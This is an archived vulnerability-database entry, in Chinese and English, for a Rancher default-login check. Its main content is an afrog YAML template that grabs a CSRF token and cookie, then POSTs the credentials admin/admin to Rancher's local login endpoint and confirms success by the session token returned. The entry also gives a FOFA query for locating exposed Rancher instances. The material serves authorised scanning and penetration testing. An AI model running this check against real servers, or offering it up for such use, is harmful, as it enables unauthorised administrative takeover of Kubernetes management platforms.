---
title: 'rancher-default-password: Rancher Default Login'
cve: ''
severity: 高危
type: ''
vendor: suse
product: Rancher
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rancher-default-password.yaml
biupoc_url: https://poc.biu.life/ti/3bW9X0DTzHdxmENMGHb70rppU5eSJWDNtdAbMiR5vRmOvYbK2ApPzPLWbggs9nu-obS8HDVXPEJECBbJKwk
references:
- https://www.reddit.com/r/rancher/comments/1ck9oc6/rancher_default_password/
- https://ranchermanager.docs.rancher.com/getting-started/installation-and-upgrade/resources/bootstrap-password
- https://ranchermanager.docs.rancher.com/how-to-guides/new-user-guides/authentication-permissions-and-global-configuration/authentication-config/create-local-users
- https://medium.com/nerd-for-tech/ensure-having-a-rancher-admin-4ee62cd066e1
- https://superuser.com/questions/1462519/rancheros-default-password
- https://github.com/rancher/os/issues/2842
- https://stackoverflow.com/questions/69768810/how-to-log-into-rancher-bootstrap-after-installing-using-helm
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/rancher-default-login_25799
---

# rancher-default-password: Rancher Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3bW9X0DTzHdxmENMGHb70rppU5eSJWDNtdAbMiR5vRmOvYbK2ApPzPLWbggs9nu-obS8HDVXPEJECBbJKwk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rancher
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rancher is a open-source multi-cluster orchestration platform, lets operations teams deploy, manage and secure enterprise Kubernetes.fofa: app="RANCHER-容器管理"

## PoC

```yaml
id: rancher-default-password

info:
  name: Rancher Default Login
  author: princechaddha
  severity: high
  verified: true
  description: |
    Rancher is a open-source multi-cluster orchestration platform, lets operations teams deploy, manage and secure enterprise Kubernetes.
    fofa: app="RANCHER-容器管理"
  reference:
    - https://github.com/rancher/rancher
  tags: rancher,defaultpassword
  created: 2023/10/30

rules:
  r0:
    request:
      method: GET
      path: /v3/settings/first-login
    expression: response.status == 200 && response.headers["set-cookie"].contains('CSRF=')
    output:
      search: '"CSRF=(?P<csrf>.*?);".bsubmatch(response.raw_header)'
      csrf: search["csrf"]
      search1: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie: search1["cookie"]
  r1:
    request:
      method: POST
      path: /v3-public/localProviders/local?action=login
      headers:
        Cookie: "{{cookie}}"
        X-Api-Csrf: "{{csrf}}"
      body: |
        {"username":"admin","password":"admin","description":"UI Session","responseType":"cookie","labels":{"ui-session":"true"}}
    expression: response.status == 200 && response.raw_header.ibcontains(b'R_SESS=token')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_rancher-default-password-rancher-default-login.yaml`](../../pocs/2025/2025_rancher-default-password-rancher-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rancher-default-password.yaml
- https://www.reddit.com/r/rancher/comments/1ck9oc6/rancher_default_password/
- https://ranchermanager.docs.rancher.com/getting-started/installation-and-upgrade/resources/bootstrap-password
- https://ranchermanager.docs.rancher.com/how-to-guides/new-user-guides/authentication-permissions-and-global-configuration/authentication-config/create-local-users
- https://medium.com/nerd-for-tech/ensure-having-a-rancher-admin-4ee62cd066e1
- https://superuser.com/questions/1462519/rancheros-default-password
- https://github.com/rancher/os/issues/2842
- https://stackoverflow.com/questions/69768810/how-to-log-into-rancher-bootstrap-after-installing-using-helm
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/rancher-default-login_25799
